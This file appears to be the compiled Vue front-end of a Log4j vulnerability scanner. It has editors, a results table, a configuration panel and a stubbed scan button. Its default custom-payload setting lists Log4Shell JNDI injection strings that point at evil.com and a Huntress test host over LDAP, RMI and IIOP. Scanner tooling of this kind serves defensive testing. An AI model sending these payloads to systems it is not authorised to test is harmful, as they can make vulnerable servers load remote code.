"use strict";
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const vue_1 = require("vue");
const tcpBus_1 = __importDefault(require("@/components/js/utils/tcpBus")); // 引入TCP事件总线
const alert_1 = require("@/components/js/utils/alert"); //全局弹窗
// 保存取消订阅函数，组件销毁时调用
let unsubscribeTcp = null;
// 高亮编辑器功能函数
const formatHighlightText = (text) => {
    if (!text)
        return '';
    let highlightedText = text;
    // 高亮协议头 (冒号左边的文本为浅蓝色)
    highlightedText = highlightedText.replace(/^([A-Za-z-]+):/gm, '<span class="log4j-header-name">$1</span>:');
    // 高亮GET参数 (URL中的参数)
    highlightedText = highlightedText.replace(/(\?|&)([^=&\s]+)=([^&\s]*)/g, '$1<span class="log4j-param-name">$2</span>=<span class="log4j-param-value">$3</span>');
    // 高亮JSON参数
    highlightedText = highlightedText.replace(/"([^"]+)":\s*"([^"]*)"/g, '"<span class="log4j-param-name">$1</span>": "<span class="log4j-param-value">$2</span>"');
    // 高亮Log4j payload
    highlightedText = highlightedText.replace(/(\$\{[^}]+\})/g, '<span class="log4j-payload-highlight">$1</span>');
    return highlightedText.replace(/\n/g, '<br>');
};
const saveCaretPosition = (element) => {
    const selection = window.getSelection();
    if (selection.rangeCount === 0)
        return 0;
    const range = selection.getRangeAt(0);
    const preCaretRange = range.cloneRange();
    preCaretRange.selectNodeContents(element);
    preCaretRange.setEnd(range.endContainer, range.endOffset);
    return preCaretRange.toString().length;
};
const restoreCaretPosition = (element, position) => {
    const selection = window.getSelection();
    const range = document.createRange();
    let charIndex = 0;
    let nodeStack = [element];
    let node;
    let foundStart = false;
    while (!foundStart && (node = nodeStack.pop())) {
        if (node.nodeType === Node.TEXT_NODE) {
            const nextCharIndex = charIndex + node.textContent.length;
            if (position >= charIndex && position <= nextCharIndex) {
                range.setStart(node, position - charIndex);
                range.setEnd(node, position - charIndex);
                foundStart = true;
            }
            charIndex = nextCharIndex;
        }
        else {
            for (let i = node.childNodes.length - 1; i >= 0; i--) {
                nodeStack.push(node.childNodes[i]);
            }
        }
    }
    if (foundStart) {
        selection.removeAllRanges();
        selection.addRange(range);
    }
};
// 响应式数据
const activeMainTab = (0, vue_1.ref)('scan');
const activeTab = (0, vue_1.ref)('request');
const searchQuery = (0, vue_1.ref)('');
const tableHeight = (0, vue_1.ref)(300);
const inputAreaHeight = (0, vue_1.ref)(200);
const isDragging = (0, vue_1.ref)(false);
const hoverRow = (0, vue_1.ref)(null);
const selectedRow = (0, vue_1.ref)(null);
const TextRequestContent1 = (0, vue_1.ref)(`GET /api/test HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: application/json
Authorization: Bearer token123

`);
const TextRequestContent2 = (0, vue_1.ref)(`GET /api/test HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: application/json
Authorization: Bearer token123

`);
// 编辑器相关的 refs
const editableDiv1 = (0, vue_1.ref)(null);
const editableDiv2 = (0, vue_1.ref)(null);
const lineNumberDiv1 = (0, vue_1.ref)(null);
const lineNumberDiv2 = (0, vue_1.ref)(null);
// 扫描数据
const scanData = (0, vue_1.ref)([
    {
        id: 1,
        host: '192.168.1.100',
        requestUrl: 'http://example.com/api/login',
        statusCode: 200,
        selected: false
    },
    {
        id: 2,
        host: '192.168.1.101',
        requestUrl: 'http://test.com/vulnerable-endpoint',
        statusCode: 500,
        selected: false
    },
    {
        id: 3,
        host: '192.168.1.102',
        requestUrl: 'http://app.example.com/log4j-test',
        statusCode: 404,
        selected: false
    }
]);
// 扫描选项
const scanOptions = [
    'HTTP Header注入检测',
    'POST参数注入检测',
    'GET参数注入检测',
    'Cookie注入检测',
    'User-Agent注入检测',
    'Referer注入检测',
    'X-Forwarded-For注入检测',
    'JSON参数注入检测',
    'XML参数注入检测',
    'multipart/form-data注入检测',
    '路径参数注入检测',
    'WebSocket消息注入检测',
    '自定义Payload检测'
];
// 模块配置数据
const moduleConfig = (0, vue_1.reactive)({
    platform: '',
    platformUrl: '',
    mergeParams: false,
    options: Array(13).fill(false),
    customPayload: `\${jndi:ldap://log4shell.huntress.com/hostname}
\${jndi:dns://log4shell.huntress.com/hostname}
\${jndi:rmi://evil.com/Object}
\${jndi:ldap://evil.com:1389/Object}
\${jndi:iiop://evil.com:1099/Object}`
});
// 拖拽相关
let dragStartY = 0;
// 计算行数
const linesCount1 = (0, vue_1.computed)(() => {
    if (!editableDiv1.value)
        return 1;
    const content = editableDiv1.value.innerText || '';
    return Math.max(1, content.split(/\r?\n/).length);
});
const linesCount2 = (0, vue_1.computed)(() => {
    if (!editableDiv2.value)
        return 1;
    const content = editableDiv2.value.innerText || '';
    return Math.max(1, content.split(/\r?\n/).length);
});
// 计算属性
const filteredData = (0, vue_1.computed)(() => {
    return scanData.value.filter((item) => item.host.toLowerCase().includes(searchQuery.value.toLowerCase()) ||
        item.requestUrl.toLowerCase().includes(searchQuery.value.toLowerCase()) ||
        item.statusCode.toString().includes(searchQuery.value));
});
// 输入事件处理
// 输入事件处理（根据 id 选择对应编辑框）
function onInput(id) {
    const el = id === 1 ? editableDiv1.value : editableDiv2.value;
    if (!el)
        return;
    const caretPos = saveCaretPosition(el);
    const scrollTop = el.scrollTop;
    el.innerHTML = formatHighlightText(el.innerText);
    if (id === 1) {
        TextRequestContent1.value = el.innerText;
    }
    else {
        TextRequestContent2.value = el.innerText; // ✅ 同步响应内容
    }
    setTimeout(() => {
        restoreCaretPosition(el, caretPos);
        el.scrollTop = scrollTop;
    }, 0);
}
// 计算行号的方法
const getLineCount = (content) => {
    if (!content)
        return [1];
    const lines = content.split('\n');
    return Array.from({ length: lines.length }, (_, i) => i + 1);
};
// 滚动同步行号
const syncScroll = (id) => {
    if (id === 1 && editableDiv1.value && lineNumberDiv1.value) {
        lineNumberDiv1.value.scrollTop = editableDiv1.value.scrollTop;
    }
    else if (id === 2 && editableDiv2.value && lineNumberDiv2.value) {
        lineNumberDiv2.value.scrollTop = editableDiv2.value.scrollTop;
    }
};
// 开始拖拽
const startDrag = (event) => {
    isDragging.value = true;
    dragStartY = event.clientY;
    document.addEventListener('mousemove', onDrag);
    document.addEventListener('mouseup', stopDrag);
    document.body.style.userSelect = 'none';
    document.body.style.cursor = 'ns-resize';
    event.preventDefault();
};
// 拖拽过程
const onDrag = (event) => {
    if (!isDragging.value)
        return;
    const deltaY = event.clientY - dragStartY;
    const minHeight = 150;
    const maxTableHeight = window.innerHeight - 300;
    let newTableHeight = tableHeight.value + deltaY;
    let newEditorHeight = inputAreaHeight.value - deltaY;
    if (newTableHeight < minHeight) {
        newTableHeight = minHeight;
        newEditorHeight = inputAreaHeight.value + (tableHeight.value - minHeight);
    }
    else if (newEditorHeight < minHeight) {
        newEditorHeight = minHeight;
        newTableHeight = tableHeight.value + (inputAreaHeight.value - minHeight);
    }
    if (newTableHeight > maxTableHeight) {
        newTableHeight = maxTableHeight;
    }
    tableHeight.value = newTableHeight;
    inputAreaHeight.value = newEditorHeight;
    dragStartY = event.clientY;
};
// 停止拖拽
const stopDrag = () => {
    isDragging.value = false;
    document.removeEventListener('mousemove', onDrag);
    document.removeEventListener('mouseup', stopDrag);
    document.body.style.userSelect = '';
    document.body.style.cursor = '';
};
// 全选功能
const handleSelectAll = () => {
    const allSelected = scanData.value.every((item) => item.selected);
    scanData.value.forEach((item) => {
        item.selected = !allSelected;
    });
};
// 切换行选择
const toggleRowSelection = (id) => {
    const item = scanData.value.find((item) => item.id === id);
    if (item) {
        item.selected = !item.selected;
    }
};
// 选择行
const selectRow = (index) => {
    selectedRow.value = index;
};
// 保存配置
const saveConfig = () => {
    console.log('保存配置:', moduleConfig);
    alert_1.$alert.info('提示', '配置已保存!');
};
// 开始扫描
const startScan = () => {
    console.log('开始Log4j扫描');
    alert_1.$alert.info('开始扫描Log4j漏洞', '开始扫描Log4j漏洞!');
};
function log4j_scan_TcpOnReceiveGoData() {
    console.log('[log4j_scan] 监听TCP任务数据初始化');
    // 改为订阅总线，不再直接调用 window.api.onReceiveGoData
    unsubscribeTcp = tcpBus_1.default.on('log4j_scan', (commStr1, commStr2, commStr3, commStr4, source, data) => {
        try {
            const uint8 = new Uint8Array(data);
            const decoder = new TextDecoder('utf-8');
            // console.log('[debug_go_tcp]收到 Go 数据:', strData);
            //serverResponse.value = decoder.decode(uint8);
        }
        catch (err) {
            console.error('❌ [log4j_scan]handleReceivedData 异常:', err.stack); // 堆栈完整
        }
    });
}
// 初始化
(0, vue_1.onMounted)(() => {
    const containerHeight = window.innerHeight - 200;
    tableHeight.value = Math.floor(containerHeight * 0.6);
    inputAreaHeight.value = Math.floor(containerHeight * 0.4);
    log4j_scan_TcpOnReceiveGoData();
    if (editableDiv1.value)
        editableDiv1.value.innerHTML = formatHighlightText('');
    if (editableDiv2.value)
        editableDiv2.value.innerHTML = formatHighlightText('');
});
//卸载组件
(0, vue_1.onUnmounted)(() => {
    if (unsubscribeTcp) {
        unsubscribeTcp();
        unsubscribeTcp = null;
    }
});
// 清理事件监听器
(0, vue_1.onBeforeUnmount)(() => {
    document.removeEventListener('mousemove', onDrag);
    document.removeEventListener('mouseup', stopDrag);
});
const __VLS_ctx = {
    ...{},
    ...{},
};
let __VLS_components;
let __VLS_intrinsics;
let __VLS_directives;
/** @type {__VLS_StyleScopedClasses['log4j-nav-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-nav-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-search-input-group']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-search-button']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-table-header']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-table-row']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-table-row']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-table-body']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-resize-divider']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-resize-divider']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-sub-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-sub-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-active']} */ ;
/** @type {__VLS_StyleScopedClasses['highlight-editable-div']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-config-panel']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-form-input']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-form-textarea']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-checkbox-group']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-option-item']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-option-item']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn-primary']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn-success']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-form-row']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-form-group-horizontal']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-options-grid']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-action-section']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-container" },
});
/** @type {__VLS_StyleScopedClasses['log4j-container']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.nav, __VLS_intrinsics.nav)({
    ...{ class: "log4j-main-navigation" },
});
/** @type {__VLS_StyleScopedClasses['log4j-main-navigation']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-nav-tabs-wrapper" },
});
/** @type {__VLS_StyleScopedClasses['log4j-nav-tabs-wrapper']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ onClick: (...[$event]) => {
            __VLS_ctx.activeMainTab = 'scan';
            // @ts-ignore
            [activeMainTab,];
        } },
    ...{ class: "log4j-nav-tab" },
    ...{ class: ({ 'log4j-active': __VLS_ctx.activeMainTab === 'scan' }) },
});
/** @type {__VLS_StyleScopedClasses['log4j-nav-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-active']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    ...{ class: "log4j-tab-icon" },
    width: "14",
    height: "14",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
/** @type {__VLS_StyleScopedClasses['log4j-tab-icon']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.circle)({
    cx: "11",
    cy: "11",
    r: "8",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.line)({
    x1: "21",
    y1: "21",
    x2: "16.65",
    y2: "16.65",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ onClick: (...[$event]) => {
            __VLS_ctx.activeMainTab = 'config';
            // @ts-ignore
            [activeMainTab, activeMainTab,];
        } },
    ...{ class: "log4j-nav-tab" },
    ...{ class: ({ 'log4j-active': __VLS_ctx.activeMainTab === 'config' }) },
});
/** @type {__VLS_StyleScopedClasses['log4j-nav-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-active']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    ...{ class: "log4j-tab-icon" },
    width: "14",
    height: "14",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
/** @type {__VLS_StyleScopedClasses['log4j-tab-icon']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.circle)({
    cx: "12",
    cy: "12",
    r: "3",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.path)({
    d: "M19.07 4.93a10 10 0 0 1 0 14.14M4.93 4.93a10 10 0 0 0 0 14.14M12 2v2M12 20v2M2 12h2M20 12h2",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.main, __VLS_intrinsics.main)({
    ...{ class: "log4j-main-content" },
});
/** @type {__VLS_StyleScopedClasses['log4j-main-content']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.section, __VLS_intrinsics.section)({
    ...{ class: "log4j-scan-panel" },
});
__VLS_asFunctionalDirective(__VLS_directives.vShow, {})(null, { ...__VLS_directiveBindingRestFields, value: (__VLS_ctx.activeMainTab === 'scan') }, null, null);
/** @type {__VLS_StyleScopedClasses['log4j-scan-panel']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-search-section" },
});
/** @type {__VLS_StyleScopedClasses['log4j-search-section']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-search-input-group" },
});
/** @type {__VLS_StyleScopedClasses['log4j-search-input-group']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.input)({
    type: "text",
    ...{ class: "log4j-search-input" },
    placeholder: "搜索主机、URL或状态码...",
    value: (__VLS_ctx.searchQuery),
});
/** @type {__VLS_StyleScopedClasses['log4j-search-input']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ class: "log4j-search-button" },
});
/** @type {__VLS_StyleScopedClasses['log4j-search-button']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    width: "13",
    height: "13",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.circle)({
    cx: "11",
    cy: "11",
    r: "8",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.line)({
    x1: "21",
    y1: "21",
    x2: "16.65",
    y2: "16.65",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-table-section" },
});
/** @type {__VLS_StyleScopedClasses['log4j-table-section']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-table-container" },
    ...{ style: ({ height: `${__VLS_ctx.tableHeight}px` }) },
});
/** @type {__VLS_StyleScopedClasses['log4j-table-container']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.table, __VLS_intrinsics.table)({
    ...{ class: "log4j-data-table" },
});
/** @type {__VLS_StyleScopedClasses['log4j-data-table']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.thead, __VLS_intrinsics.thead)({
    ...{ class: "log4j-table-header" },
});
/** @type {__VLS_StyleScopedClasses['log4j-table-header']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.tr, __VLS_intrinsics.tr)({});
__VLS_asFunctionalElement1(__VLS_intrinsics.th, __VLS_intrinsics.th)({
    ...{ class: "log4j-checkbox-column" },
});
/** @type {__VLS_StyleScopedClasses['log4j-checkbox-column']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-checkbox-wrapper" },
});
/** @type {__VLS_StyleScopedClasses['log4j-checkbox-wrapper']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.input)({
    ...{ onChange: (__VLS_ctx.handleSelectAll) },
    type: "checkbox",
    checked: (__VLS_ctx.scanData.every(item => item.selected)),
});
__VLS_asFunctionalElement1(__VLS_intrinsics.span, __VLS_intrinsics.span)({
    ...{ class: "log4j-column-title" },
});
/** @type {__VLS_StyleScopedClasses['log4j-column-title']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.th, __VLS_intrinsics.th)({
    ...{ style: {} },
});
__VLS_asFunctionalElement1(__VLS_intrinsics.th, __VLS_intrinsics.th)({
    ...{ style: {} },
});
__VLS_asFunctionalElement1(__VLS_intrinsics.th, __VLS_intrinsics.th)({
    ...{ style: {} },
});
__VLS_asFunctionalElement1(__VLS_intrinsics.tbody, __VLS_intrinsics.tbody)({
    ...{ class: "log4j-table-body" },
});
/** @type {__VLS_StyleScopedClasses['log4j-table-body']} */ ;
for (const [item, index] of __VLS_vFor((__VLS_ctx.filteredData))) {
    __VLS_asFunctionalElement1(__VLS_intrinsics.tr, __VLS_intrinsics.tr)({
        ...{ onMouseover: (...[$event]) => {
                __VLS_ctx.hoverRow = index;
                // @ts-ignore
                [activeMainTab, activeMainTab, searchQuery, tableHeight, handleSelectAll, scanData, filteredData, hoverRow,];
            } },
        ...{ onMouseleave: (...[$event]) => {
                __VLS_ctx.hoverRow = null;
                // @ts-ignore
                [hoverRow,];
            } },
        ...{ onClick: (...[$event]) => {
                __VLS_ctx.selectRow(index);
                // @ts-ignore
                [selectRow,];
            } },
        key: (item.id),
        ...{ class: "log4j-table-row" },
        ...{ class: ({
                'log4j-row-hover': __VLS_ctx.hoverRow === index,
                'log4j-row-selected': __VLS_ctx.selectedRow === index
            }) },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-table-row']} */ ;
    /** @type {__VLS_StyleScopedClasses['log4j-row-hover']} */ ;
    /** @type {__VLS_StyleScopedClasses['log4j-row-selected']} */ ;
    __VLS_asFunctionalElement1(__VLS_intrinsics.td, __VLS_intrinsics.td)({
        ...{ class: "log4j-checkbox-cell" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-checkbox-cell']} */ ;
    __VLS_asFunctionalElement1(__VLS_intrinsics.input)({
        ...{ onChange: (...[$event]) => {
                __VLS_ctx.toggleRowSelection(item.id);
                // @ts-ignore
                [hoverRow, selectedRow, toggleRowSelection,];
            } },
        ...{ onClick: () => { } },
        type: "checkbox",
        checked: (item.selected),
    });
    __VLS_asFunctionalElement1(__VLS_intrinsics.span, __VLS_intrinsics.span)({
        ...{ class: "log4j-row-number" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-row-number']} */ ;
    (item.id);
    __VLS_asFunctionalElement1(__VLS_intrinsics.td, __VLS_intrinsics.td)({
        ...{ class: "log4j-data-cell" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-data-cell']} */ ;
    (item.host);
    __VLS_asFunctionalElement1(__VLS_intrinsics.td, __VLS_intrinsics.td)({
        ...{ class: "log4j-data-cell" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-data-cell']} */ ;
    (item.requestUrl);
    __VLS_asFunctionalElement1(__VLS_intrinsics.td, __VLS_intrinsics.td)({
        ...{ class: "log4j-data-cell" },
        ...{ class: (`log4j-status-${Math.floor(item.statusCode / 100)}xx`) },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-data-cell']} */ ;
    (item.statusCode);
    // @ts-ignore
    [];
}
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ onMousedown: (__VLS_ctx.startDrag) },
    ...{ class: "log4j-resize-divider" },
});
/** @type {__VLS_StyleScopedClasses['log4j-resize-divider']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-divider-handle" },
});
/** @type {__VLS_StyleScopedClasses['log4j-divider-handle']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.nav, __VLS_intrinsics.nav)({
    ...{ class: "log4j-sub-navigation" },
});
/** @type {__VLS_StyleScopedClasses['log4j-sub-navigation']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-sub-tabs" },
});
/** @type {__VLS_StyleScopedClasses['log4j-sub-tabs']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ onClick: (...[$event]) => {
            __VLS_ctx.activeTab = 'request';
            // @ts-ignore
            [startDrag, activeTab,];
        } },
    ...{ class: "log4j-sub-tab" },
    ...{ class: ({ 'log4j-active': __VLS_ctx.activeTab === 'request' }) },
});
/** @type {__VLS_StyleScopedClasses['log4j-sub-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-active']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    ...{ class: "log4j-tab-icon" },
    width: "13",
    height: "13",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
/** @type {__VLS_StyleScopedClasses['log4j-tab-icon']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.line)({
    x1: "22",
    y1: "2",
    x2: "11",
    y2: "13",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.polygon)({
    points: "22 2 15 22 11 13 2 9 22 2",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ onClick: (...[$event]) => {
            __VLS_ctx.activeTab = 'response';
            // @ts-ignore
            [activeTab, activeTab,];
        } },
    ...{ class: "log4j-sub-tab" },
    ...{ class: ({ 'log4j-active': __VLS_ctx.activeTab === 'response' }) },
});
/** @type {__VLS_StyleScopedClasses['log4j-sub-tab']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-active']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    ...{ class: "log4j-tab-icon" },
    width: "13",
    height: "13",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
/** @type {__VLS_StyleScopedClasses['log4j-tab-icon']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.polyline)({
    points: "16 16 12 20 8 16",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.line)({
    x1: "12",
    y1: "4",
    x2: "12",
    y2: "20",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-content-editor" },
    ...{ style: ({ height: `${__VLS_ctx.inputAreaHeight}px` }) },
});
/** @type {__VLS_StyleScopedClasses['log4j-content-editor']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-editor-panel" },
});
__VLS_asFunctionalDirective(__VLS_directives.vShow, {})(null, { ...__VLS_directiveBindingRestFields, value: (__VLS_ctx.activeTab === 'request') }, null, null);
/** @type {__VLS_StyleScopedClasses['log4j-editor-panel']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-code-editor-container" },
});
/** @type {__VLS_StyleScopedClasses['log4j-code-editor-container']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-line-numbers" },
});
/** @type {__VLS_StyleScopedClasses['log4j-line-numbers']} */ ;
for (const [lineNumberDiv1] of __VLS_vFor((__VLS_ctx.getLineCount(__VLS_ctx.TextRequestContent1)))) {
    __VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
        key: (lineNumberDiv1),
        ...{ class: "line-number" },
    });
    /** @type {__VLS_StyleScopedClasses['line-number']} */ ;
    (lineNumberDiv1);
    // @ts-ignore
    [activeTab, activeTab, inputAreaHeight, getLineCount, TextRequestContent1,];
}
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ onInput: (...[$event]) => {
            __VLS_ctx.onInput(1);
            // @ts-ignore
            [onInput,];
        } },
    ...{ onScroll: (...[$event]) => {
            __VLS_ctx.syncScroll(1);
            // @ts-ignore
            [syncScroll,];
        } },
    ...{ class: "highlight-editable-div" },
    contenteditable: "true",
    spellcheck: "false",
    ref: "editableDiv1",
    placeholder: "请输入请求内容...",
});
/** @type {__VLS_StyleScopedClasses['highlight-editable-div']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-editor-panel" },
});
__VLS_asFunctionalDirective(__VLS_directives.vShow, {})(null, { ...__VLS_directiveBindingRestFields, value: (__VLS_ctx.activeTab === 'response') }, null, null);
/** @type {__VLS_StyleScopedClasses['log4j-editor-panel']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-code-editor-container" },
});
/** @type {__VLS_StyleScopedClasses['log4j-code-editor-container']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-line-numbers" },
});
/** @type {__VLS_StyleScopedClasses['log4j-line-numbers']} */ ;
for (const [lineNumberDiv2] of __VLS_vFor((__VLS_ctx.getLineCount(__VLS_ctx.TextRequestContent2)))) {
    __VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
        key: (lineNumberDiv2),
        ...{ class: "line-number" },
    });
    /** @type {__VLS_StyleScopedClasses['line-number']} */ ;
    (lineNumberDiv2);
    // @ts-ignore
    [activeTab, getLineCount, TextRequestContent2,];
}
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ onInput: (...[$event]) => {
            __VLS_ctx.onInput(2);
            // @ts-ignore
            [onInput,];
        } },
    ...{ onScroll: (...[$event]) => {
            __VLS_ctx.syncScroll(2);
            // @ts-ignore
            [syncScroll,];
        } },
    ...{ class: "highlight-editable-div" },
    contenteditable: "true",
    spellcheck: "false",
    ref: "editableDiv2",
    placeholder: "请输入响应内容...",
});
/** @type {__VLS_StyleScopedClasses['highlight-editable-div']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.section, __VLS_intrinsics.section)({
    ...{ class: "log4j-config-panel" },
});
__VLS_asFunctionalDirective(__VLS_directives.vShow, {})(null, { ...__VLS_directiveBindingRestFields, value: (__VLS_ctx.activeMainTab === 'config') }, null, null);
/** @type {__VLS_StyleScopedClasses['log4j-config-panel']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-config-card" },
});
/** @type {__VLS_StyleScopedClasses['log4j-config-card']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-card-header" },
});
/** @type {__VLS_StyleScopedClasses['log4j-card-header']} */ ;
